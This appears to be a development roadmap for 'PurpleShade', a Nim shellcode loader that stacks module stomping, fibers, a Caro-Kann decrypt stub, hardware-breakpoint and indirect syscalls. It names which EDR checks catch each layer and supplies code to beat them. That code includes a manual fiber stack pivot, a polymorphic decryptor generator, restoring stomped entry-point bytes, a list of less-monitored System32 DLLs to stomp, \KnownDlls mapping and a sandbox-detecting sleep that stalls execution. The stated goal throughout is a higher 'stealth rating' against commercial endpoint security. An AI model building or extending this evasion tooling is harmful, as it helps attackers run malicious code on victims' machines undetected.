# PurpleShade - Future Improvements

Technical analysis and improvement roadmap for the ultimate LOCAL stealth combo:
**Fibers + Module Stomping + Caro-Kann + Exception Dispatcher + Indirect Syscalls**

---

## Current Implementation Analysis

### Layer Stack

```
LAYER 5: Fibers (Execution)
  - Uses WinAPI: ConvertThreadToFiber, CreateFiber, SwitchToFiber
  - File: injection/fibers.nim (lines 17, 74, 94, 142, 337, 359, etc.)

LAYER 4: Module Stomping (Memory Attribution)
  - Stomps DLL ENTRY POINT (AddressOfEntryPoint)
  - Default DLL: combase.dll (builder/all_builder.nim:369)
  - File: injection/module_stomping.nim (lines 141-142, 184-200)

LAYER 3: Caro-Kann (Memory Evasion)
  - Fixed 1536-byte stub loaded from decryptprotect.bin
  - 4 hardcoded egg patterns for patching
  - File: crypto/all_crypto.nim (line 133: loadCaroKannStub)

LAYER 2: Exception Dispatcher (Syscall Enhancement)
  - Sets hardware breakpoints DR0-DR3 on syscall addresses
  - DR registers cleared ONLY when shellcode completes (line 206-207)
  - Unhook called at END of execution (execution.nim:2417)
  - File: syscalls/exception_dispatcher.nim

LAYER 1: Syscall Dispatch (API Evasion)
  - Indirect Syscalls: Halo's Gate + Freshy Calls trampoline (4KB RX allocation)
  - HWBP Syscalls: DR0 + VEH dispatch (no syscall instruction in binary)
  - File: syscalls/definitions.nim, syscalls/hwbp_syscalls.nim
```

---

## Verified Pain Points

### 1. Module Stomping: Entry Point Modification (CRITICAL)

**Current Code:**
```nim
# injection/module_stomping.nim:141-142
let entryRVA = ntHeaders.OptionalHeader.AddressOfEntryPoint
let entryPoint = cast[PVOID](cast[int](hMappedModule) + entryRVA)
```

**Problem:** Entry point is THE most integrity-checked location in a DLL. EDRs hash DllMain and compare against known-good values.

**Detection:** CrowdStrike, SentinelOne, Defender ATP all perform module integrity checks.

---

### 2. Module Stomping: Default DLL is combase.dll (HIGH)

**Current Code:**
```nim
# builder/all_builder.nim:369
else: "C:\\Windows\\System32\\combase.dll"
```

**Problem:** combase.dll is a high-value target, frequently monitored. Known to be stomped by malware.

**Detection:** Behavioral heuristics flag combase.dll modifications.

---

### 3. Fibers: Uses WinAPI Calls (MEDIUM-HIGH)

**Current Code:**
```nim
# injection/fibers.nim:17, 74, 94
let mainFiber = ConvertThreadToFiber(nil)
let shellcodeFiber = CreateFiber(...)
SwitchToFiber(shellcodeFiber)
```

**Problem:** Modern EDRs (2023+) hook fiber APIs after technique became popular.

**Detection:** ConvertThreadToFiber + CreateFiber + SwitchToFiber sequence is signatured.

---

### 4. Caro-Kann: Fixed Stub (MEDIUM)

**Current Code:**
```nim
# crypto/all_crypto.nim:133-140
proc loadCaroKannStub(): seq[byte] =
  let stubPath = getAppDir() / "decryptprotect.bin"
  let stubData = readFile(stubPath)
  # ... returns fixed 1536 bytes
```

**Problem:** Fixed stub binary has constant patterns. 4 egg patterns (0x88888888, 0xDEAD10AF, etc.) are searchable.

**Detection:** Static signature on stub, memory scanner pattern match.

---

### 5. Exception Dispatcher: DR Registers Persist (MEDIUM)

**Current Code:**
```nim
# syscalls/exception_dispatcher.nim:206-207
# DR cleared only INSIDE exception handler when shellcode completes:
contextRecord.Dr0 = 0
contextRecord.Dr7 = 0

# Unhook at END of execution (execution.nim:2417)
discard unhookExceptionDispatcher()
```

**Problem:** During entire setup phase and shellcode execution, DR0-DR7 are populated with syscall addresses. Kernel can read DR registers anytime.

**Detection:** EDRs monitoring DR7 changes (debug register tampering).

---

### 6. Entry Point Not Restored (MEDIUM)

**Current Code:**
```nim
# injection/module_stomping.nim:198-206
# Only PROTECTION is restored, not CONTENT:
if VirtualProtect(entryPoint, SIZE_T(shellcode.len), oldProtect, addr dummy) == 0:
  # ...
```

**Problem:** Entry point remains stomped for entire execution. Integrity checks at any point will fail.

**Detection:** Memory forensics, periodic integrity scans.

---

### 7. Module Mapping via CreateFile + NtCreateSection (LOW-MEDIUM)

**Current Code:**
```nim
# injection/module_stomping.nim uses:
CreateFileW(dllPath, ...)
NtCreateSection(hFile, SEC_IMAGE, ...)
NtMapViewOfSection(...)
```

**Problem:** Mapping system DLL via SEC_IMAGE is unusual loader behavior. Normal apps use LoadLibrary.

**Detection:** Behavioral heuristics flag SEC_IMAGE on system DLLs.

---

## Improvement Roadmap

### Priority 1: Stomp Non-Entry Location

**Current:** Stomps AddressOfEntryPoint (DllMain)
**Improvement:** Stomp padding bytes or large function in .text section

```nim
proc findStompableRegion(dllBase: pointer, requiredSize: int): pointer =
  # Parse .text section
  # Find alignment padding (0xCC bytes) or large function
  # Return address with enough space
  # Entry point remains untouched
```

**Benefit:** Entry point integrity preserved, harder to detect
**Complexity:** Medium
**Impact:** +0.5 stealth rating

---

### Priority 2: Manual Fiber Implementation

**Current:** Uses ConvertThreadToFiber, CreateFiber, SwitchToFiber WinAPI
**Improvement:** Direct TEB manipulation and stack pivot

```nim
proc manualFiberSwitch(targetRsp, targetRip: pointer) {.asmNoStackFrame.} =
  asm """
    # Save context to current stack
    push rbx
    push rbp
    push rdi
    push rsi
    push r12
    push r13
    push r14
    push r15

    # Pivot stack
    mov rsp, rcx  # targetRsp

    # Jump to target
    jmp rdx       # targetRip
  """
```

**Benefit:** No fiber API calls to hook, completely user-mode
**Complexity:** High
**Impact:** +0.5 stealth rating

---

### Priority 3: Polymorphic Caro-Kann Stub

**Current:** Fixed 1536-byte stub loaded from file
**Improvement:** Generate stub at build time with randomization

```nim
proc generatePolymorphicStub(shellcodeAddr, size, key: uint64): seq[byte] =
  var stub: seq[byte]

  # Random register allocation for each build
  let regs = shuffle([RAX, RBX, RCX, RDX, RSI, RDI, R8, R9])

  # Add random junk instructions (NOPs, dead code)
  stub.add(generateJunk(randint(10, 30)))

  # Decrypt loop with randomized registers
  stub.add(generateDecryptLoop(regs[0], regs[1], regs[2], key))

  # More junk
  stub.add(generateJunk(randint(5, 15)))

  # VirtualProtect call (randomized)
  stub.add(generateProtectCall(regs[3], shellcodeAddr, size))

  # Jump to shellcode
  stub.add(generateJump(shellcodeAddr))

  return stub
```

**Benefit:** No static signature possible, each build unique
**Complexity:** High
**Impact:** +0.5 stealth rating

---

### Priority 4: Restore Entry Point After Fiber Switch

**Current:** Entry point stays stomped
**Improvement:** Stub restores original bytes as first action

```nim
# Modify Caro-Kann stub to:
# 1. Save original entry point bytes during setup
# 2. First thing stub does: restore original bytes
# 3. Then continue with sleep/decrypt/execute

proc patchStubWithRestore(stub: var seq[byte],
                          entryPointAddr: pointer,
                          originalBytes: seq[byte]) =
  # Add restore code at stub start:
  # mov rdi, entryPointAddr
  # mov rsi, originalBytesEmbedded
  # mov rcx, originalBytes.len
  # rep movsb
  # ... then original stub code
```

**Benefit:** Entry point only modified for milliseconds during fiber setup
**Complexity:** Medium
**Impact:** +0.5 stealth rating

---

### Priority 5: Use Lesser-Known DLL

**Current:** combase.dll (default, heavily monitored)
**Improvement:** Allow alternative DLLs less likely to be baselined

```nim
const ALTERNATIVE_DLLS = [
  "C:\\Windows\\System32\\dbghelp.dll",     # Debug helper, rarely checked
  "C:\\Windows\\System32\\version.dll",     # Version info, small
  "C:\\Windows\\System32\\userenv.dll",     # User environment
  "C:\\Windows\\System32\\cryptbase.dll",   # Crypto primitives
  "C:\\Windows\\System32\\uxtheme.dll",     # Theme engine
]
```

**Benefit:** Less likely to have integrity baseline
**Complexity:** Low (already supports --module-stomping DLL flag)
**Impact:** +0.25 stealth rating

---

### Priority 6: Clear DR Registers After Critical Syscalls

**Current:** DR registers populated during entire execution
**Improvement:** Clear after setup phase, before shellcode runs

```nim
proc clearHardwareBreakpoints() =
  var ctx: CONTEXT
  ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS
  NtGetContextThread(GetCurrentThread(), addr ctx)
  ctx.Dr0 = 0
  ctx.Dr1 = 0
  ctx.Dr2 = 0
  ctx.Dr3 = 0
  ctx.Dr7 = 0
  NtSetContextThread(GetCurrentThread(), addr ctx)

# Call after setup syscalls complete, before SwitchToFiber:
# 1. NtAllocateVirtualMemory (with HW BP)
# 2. NtProtectVirtualMemory (with HW BP)
# 3. NtCreateSection (with HW BP)
# 4. clearHardwareBreakpoints()  <-- NEW
# 5. SwitchToFiber (no HW BP needed anymore)
```

**Benefit:** DR registers only populated during critical window
**Complexity:** Low
**Impact:** +0.25 stealth rating

---

### Priority 7: Map DLL from \KnownDlls

**Current:** CreateFileW + NtCreateSection(SEC_IMAGE)
**Improvement:** NtOpenSection on \KnownDlls object

```nim
proc mapFromKnownDlls(dllName: string): pointer =
  var objectName: UNICODE_STRING
  RtlInitUnicodeString(addr objectName, L("\\KnownDlls\\" & dllName))

  var objectAttributes: OBJECT_ATTRIBUTES
  InitializeObjectAttributes(addr objectAttributes, addr objectName,
                            OBJ_CASE_INSENSITIVE, 0, nil)

  var hSection: HANDLE
  let status = NtOpenSection(addr hSection, SECTION_MAP_READ or SECTION_MAP_EXECUTE,
                            addr objectAttributes)

  # Map the section
  var baseAddr: PVOID
  var viewSize: SIZE_T
  NtMapViewOfSection(hSection, GetCurrentProcess(), addr baseAddr, ...)

  return baseAddr
```

**Benefit:** Looks more like legitimate DLL loading, no CreateFile
**Complexity:** Medium
**Impact:** +0.25 stealth rating

---

### Priority 8: Anti-Sandbox Sleep Verification (PARTIALLY IMPLEMENTED)

**Current:** `obfuscatedSleep()` in evasion/all_evasion.nim already does timing verification with `apiHammer()`
**Improvement:** Add explicit abort on sandbox detection

```nim
proc verifiedSleep(targetMs: int): bool =
  let start = GetTickCount64()
  Sleep(targetMs)
  let elapsed = GetTickCount64() - start

  # Allow 10% tolerance
  let minExpected = targetMs - (targetMs div 10)

  if elapsed < minExpected:
    # Sandbox detected - sleep was accelerated
    return false

  return true

# In Caro-Kann stub:
if not verifiedSleep(CARO_SLEEP_MS):
  # Abort or infinite loop
  while true: Sleep(1000)
```

**Benefit:** Detect sandbox sleep acceleration
**Complexity:** Low
**Impact:** +0.25 stealth rating

---

## Stealth Rating Impact

| Improvement | Complexity | Impact |
|-------------|------------|--------|
| Stomp non-entry location | Medium | +0.5 |
| Manual fiber implementation | High | +0.5 |
| Polymorphic stub | High | +0.5 |
| Restore entry point | Medium | +0.5 |
| Lesser-known DLL | Low | +0.25 |
| Clear DR registers early | Low | +0.25 |
| Map from \KnownDlls | Medium | +0.25 |
| Anti-sandbox sleep | Low | +0.25 |

**Current Rating:** 8.5/10
**With All Improvements:** 9.5/10 (theoretical maximum for userland)

---

## Implementation Priority

### Phase 1 (Low Effort, High Impact)
1. Clear DR registers after setup
2. Use lesser-known DLL
3. Anti-sandbox sleep verification (partially done - add abort logic)

### Phase 2 (Medium Effort, High Impact)
4. Stomp non-entry location
5. Restore entry point after switch
6. Map from \KnownDlls

### Phase 3 (High Effort, Maximum Stealth)
7. Manual fiber implementation
8. Polymorphic stub generation

---

## Notes

- All improvements are additive and can be implemented incrementally
- Phase 1 can be done in 1-2 hours with minimal risk
- Phase 2 requires careful testing of PE parsing
- Phase 3 is significant refactoring work
- 9.5/10 is theoretical maximum - kernel ETW always sees syscalls
- True 10/10 requires kernel driver (out of scope)

---

## Completed Optimizations (v59-v60+)

### ✅ Conditional Syscall Initialization

**Status:** COMPLETED

**Achievement:** Achieved 15-83% reduction in syscall initialization overhead across all 9 injection techniques through compile-time conditional initialization.

**Results:**
- Worker Factory: 12 → 2-7 syscalls (42-83% reduction)
- Module Stomping: 6 → 2-4 syscalls (33-67% reduction)
- Threadless: 6 → 4 syscalls (33% reduction)
- Fibers: 3 → 1-3 syscalls (0-67% reduction)
- Pool Party: 5 syscalls (100% efficiency - zero waste)

**Best Practice for Future Features:**

When adding new injection techniques or features, maintain syscall efficiency by:

1. **Use Compile-Time Conditionals:**
   ```nim
   when USE_YOUR_FEATURE:
     initializeSyscall("NtYourSyscall")
   ```

2. **Only Initialize What You Use:**
   - Analyze each code path
   - Track which syscalls are actually called
   - Remove unused syscall initializations

3. **Document Syscall Requirements:**
   - List exact syscalls in technique documentation
   - Update TECHNIQUES.md with syscall counts
   - Update GUI syscallData structure

4. **Aim for 100% Utilization:**
   - Every initialized syscall should be used
   - No "just in case" syscall initialization
   - Profile and verify actual usage

5. **Test All Variants:**
   - Plain technique
   - With Caro-Kann
   - With RWX Hunter
   - With combinations (e.g., CK + RWX)

See `syscalls/definitions.nim` for the current implementation pattern.
